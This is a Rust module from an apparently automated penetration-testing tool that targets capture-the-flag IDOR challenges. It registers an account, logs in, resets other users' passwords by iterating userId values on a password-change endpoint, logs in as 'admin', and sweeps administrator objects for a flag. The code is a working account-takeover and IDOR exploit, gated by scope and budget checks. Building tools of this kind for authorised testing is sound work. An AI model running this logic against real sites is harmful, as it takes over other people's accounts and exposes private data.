//! Register, log in, and sweep administrator objects.
//!
//! Some IDOR challenges require a valid low-privilege session before the
//! unprotected object route is reachable. This module creates an account,
//! authenticates, and reads administrator-owned drafts/profiles.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use regex::Regex;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum RegisterIdorError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct RegisterIdorInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub session_headers: Vec<(String, String)>,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct RegisterIdorSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

pub async fn run(input: RegisterIdorInput) -> Result<RegisterIdorSummary, RegisterIdorError> {
    let target = Url::parse(&input.target)
        .map_err(|error| RegisterIdorError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    origin.set_fragment(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .redirect(reqwest::redirect::Policy::none())
        .cookie_store(true)
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| RegisterIdorError::Setup(error.to_string()))?;
    let csrf_re = Regex::new(r#"name="csrf_token"[^>]*value="([^"]+)""#)
        .expect("csrf regex");
    let csrf_re_rev = Regex::new(r#"value="([^"]+)"[^>]*name="csrf_token""#)
        .expect("csrf regex reversed");
    let mut summary = RegisterIdorSummary::default();

    if input.session_headers.is_empty() {
    let mut register_url = None;
    let mut page_text = String::new();
    for path in ["/register", "/register.php", "/signup", "/signup.php"] {
        let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &url).await? {
            continue;
        }
        summary.attempted += 1;
        let Ok(page) = client.get(url.clone()).send().await else {
            continue;
        };
        let text = page.text().await.unwrap_or_default();
        if text.to_ascii_lowercase().contains("register")
            || text.to_ascii_lowercase().contains("sign up")
        {
            register_url = Some(url);
            page_text = text;
            break;
        }
    }
    let Some(register_url) = register_url else {
        summary.notes.push("no registration form".to_string());
        return Ok(summary);
    };
    let token = csrf_re
        .captures(&page_text)
        .or_else(|| csrf_re_rev.captures(&page_text))
        .and_then(|captures| captures.get(1))
        .map(|value| value.as_str().to_string())
        .unwrap_or_default();
    let username = format!("dh{}", uuid::Uuid::new_v4().simple());
    let password = format!("Dh{}!", uuid::Uuid::new_v4().simple());
    let register_body = format!(
        "username={}&password={}&confirm_password={}&confirm={}&csrf_token={}",
        form_encode(&username),
        form_encode(&password),
        form_encode(&password),
        form_encode(&password),
        form_encode(&token)
    );
    summary.attempted += 1;
    let _ = client
        .post(register_url.clone())
        .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
        .header(reqwest::header::REFERER, register_url.as_str())
        .body(register_body)
        .send()
        .await;
    // JSON API registration used by JavaScript-only forms.
    if let Ok(api_register) = Url::parse(&format!("{origin}/api/register.php")) {
        if scope_ok(&input.scope, &input.budget, &api_register).await? {
            summary.attempted += 1;
            let _ = client
                .post(api_register.clone())
                .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                .header(reqwest::header::REFERER, register_url.as_str())
                .body(format!(
                    "username={}&email={}&password={}",
                    form_encode(&username),
                    form_encode(&format!("{username}@example.com")),
                    form_encode(&password)
                ))
                .send()
                .await;
        }
    }

    let mut login_url = Url::parse(&format!("{origin}/login")).expect("valid origin");
    let mut login_page = String::new();
    for path in ["/login", "/login.php", "/signin"] {
        let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &url).await? {
            continue;
        }
        summary.attempted += 1;
        if let Ok(response) = client.get(url.clone()).send().await {
            let status = response.status().as_u16();
            let text = response.text().await.unwrap_or_default();
            if status < 400 {
                login_url = url;
                login_page = text;
                break;
            }
        }
    }
    let login_token = csrf_re
        .captures(&login_page)
        .or_else(|| csrf_re_rev.captures(&login_page))
        .and_then(|captures| captures.get(1))
        .map(|value| value.as_str().to_string())
        .unwrap_or_default();
    summary.attempted += 1;
    let _ = client
        .post(login_url.clone())
        .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
        .header(reqwest::header::REFERER, login_url.as_str())
        .body(format!(
            "username={}&password={}&csrf_token={}",
            form_encode(&username),
            form_encode(&password),
            form_encode(&login_token)
        ))
        .send()
        .await;
    if let Ok(api_login) = Url::parse(&format!("{origin}/api/login.php")) {
        if scope_ok(&input.scope, &input.budget, &api_login).await? {
            summary.attempted += 1;
            let _ = client
                .post(api_login)
                .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                .header(reqwest::header::REFERER, login_url.as_str())
                .body(format!(
                    "username={}&password={}",
                    form_encode(&username),
                    form_encode(&password)
                ))
                .send()
                .await;
        }
    }

    // Business-logic privilege escalation: the password-change handler trusts
    // the userId parameter instead of the session identity.
    let escalated = format!("Dh{}!", uuid::Uuid::new_v4().simple());
    if let Ok(change) = Url::parse(&format!("{origin}/api/change_password.php")) {
        if scope_ok(&input.scope, &input.budget, &change).await? {
            for user_id in 1..=12_u64 {
                summary.attempted += 1;
                let _ = client
                    .post(change.clone())
                    .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                    .body(format!(
                        "oldPassword={}&newPassword={}&confirmPassword={}&userId={user_id}",
                        form_encode(&password),
                        form_encode(&escalated),
                        form_encode(&escalated)
                    ))
                    .send()
                    .await;
            }
        }
    }
    for login_path in ["/api/login.php", "/login", "/"] {
        if let Ok(url) = Url::parse(&format!("{origin}{login_path}")) {
            if scope_ok(&input.scope, &input.budget, &url).await? {
                summary.attempted += 1;
                let _ = client
                    .post(url)
                    .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                    .body(format!(
                        "username=admin&password={}",
                        form_encode(&escalated)
                    ))
                    .send()
                    .await;
            }
        }
    }

    }

    let mut paths = vec![
        "/profile.php".to_string(),
        "/profile".to_string(),
        "/admin/drafts".to_string(),
        "/administrator/drafts".to_string(),
        "/admin".to_string(),
        "/dashboard".to_string(),
        "/profile/1".to_string(),
        "/user/1".to_string(),
        "/users/1".to_string(),
        "/admin/profile".to_string(),
    ];
    for id in 1..=10 {
        paths.push(format!("/edit_draft/{id}"));
        paths.push(format!("/drafts/{id}"));
    }
    for path in paths {
        if summary.attempted >= input.max_requests {
            break;
        }
        let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &url).await? {
            continue;
        }
        summary.attempted += 1;
        let mut builder = client.get(url.clone());
        for (name, value) in &input.session_headers {
            builder = builder.header(name, value);
        }
        let Ok(response) = builder.send().await else {
            continue;
        };
        let text = response.text().await.unwrap_or_default();
        let Some(flag) = dh_core::flag::find_flag(&text) else {
            continue;
        };
        let finding = create_finding(&input, &url, &flag)?;
        summary.flag = Some(flag);
        summary.finding_id = Some(finding);
        return Ok(summary);
    }
    summary
        .notes
        .push("authenticated object sweep did not reach a flag".to_string());
    Ok(summary)
}

fn form_encode(value: &str) -> String {
    url::form_urlencoded::byte_serialize(value.as_bytes()).collect()
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, RegisterIdorError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &RegisterIdorInput,
    url: &Url,
    flag: &str,
) -> Result<FindingId, RegisterIdorError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| RegisterIdorError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("authenticated IDOR on {}", url.path()),
        class: VulnClass::Idor,
        cwe: Some("CWE-639".to_string()),
        endpoint_id: None,
        param: Some("id".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.98,
        status: FindingStatus::Validated,
        impact: Some(
            "A freshly registered low-privilege account read administrator-owned objects and the flag."
                .to_string(),
        ),
        remediation: Some(
            "Authorize every object read against the current principal.".to_string(),
        ),
        evidence: Vec::new(),
        created_by: "register-idor".to_string(),
        validated_by: Some("register-idor".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("register-idor-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "register-idor"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "register-idor",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
